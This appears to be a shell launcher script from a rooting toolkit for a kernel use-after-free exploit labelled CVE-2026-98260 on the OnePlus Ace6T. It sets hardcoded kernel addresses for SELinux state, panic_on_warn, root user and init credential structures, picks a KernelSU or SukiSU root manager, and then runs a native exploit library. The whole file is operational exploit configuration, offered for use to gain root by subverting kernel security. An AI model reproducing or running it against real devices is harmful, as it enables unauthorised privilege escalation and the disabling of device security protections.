#!/system/bin/sh
# CVE-2026-98260 (POSIX CPU timer UAF) for OnePlus Ace6T.
# Source: https://github.com/CYB3R0ID694/Shark-Moto
set -u
DIR="$(cd "$(dirname "$0")" && pwd)"
export PYB110_DIR="$DIR"
export PYB110_KMI="android16-6.12"
export PYB110_DYNAMIC_PROFILE=1
export PYB110_PROFILE_ENGINE="CVE61269"
export PYB110_TIMER_SITE="0xffffffc080368534"
export PYB110_TIMER_LOW21="0x168534"
export PYB110_COPY_LOW21="0x0f5df4"
export PYB110_SELINUX_STATE="0xffffffc082898890"
export PYB110_PANIC_ON_WARN="0xffffffc0825eade0"
export PYB110_ROOT_USER="0xffffffc082612170"
export PYB110_INIT_USER_NS="0xffffffc082611ef8"
export PYB110_INIT_UCOUNTS="0xffffffc082613b08"
export PYB110_INIT_GROUPS="0xffffffc082613638"
export PYB110_SITE_MASK="0xffff"
export PYB110_MANAGER="kernelsu"
case "${NAIWA_ROOT_MANAGER_ID:-kernelsu}" in
    *suki*) PYB110_MANAGER="sukisu" ;;
esac
export PYB110_MANAGER_PKG="${NAIWA_ROOT_MANAGER_PACKAGE:-me.weishu.kernelsu}"
export PYB110_LATE_LOAD=1
export PYB110_GATE=0
export PYB110_UNLOAD_GUARD=0
export PYB110_DISABLE_ANTIROOT=0
export PYB110_SUSFS=0
export PYB110_VFS=0
export PYB110_CHASE=0
export PYB110_UNIVERSAL=0
export PYB110_SAFE_MODE=0
echo "[98260] engine=CVE61269 dir=$DIR manager=$PYB110_MANAGER pkg=$PYB110_MANAGER_PKG"
exec "$DIR/libk61269.so" run
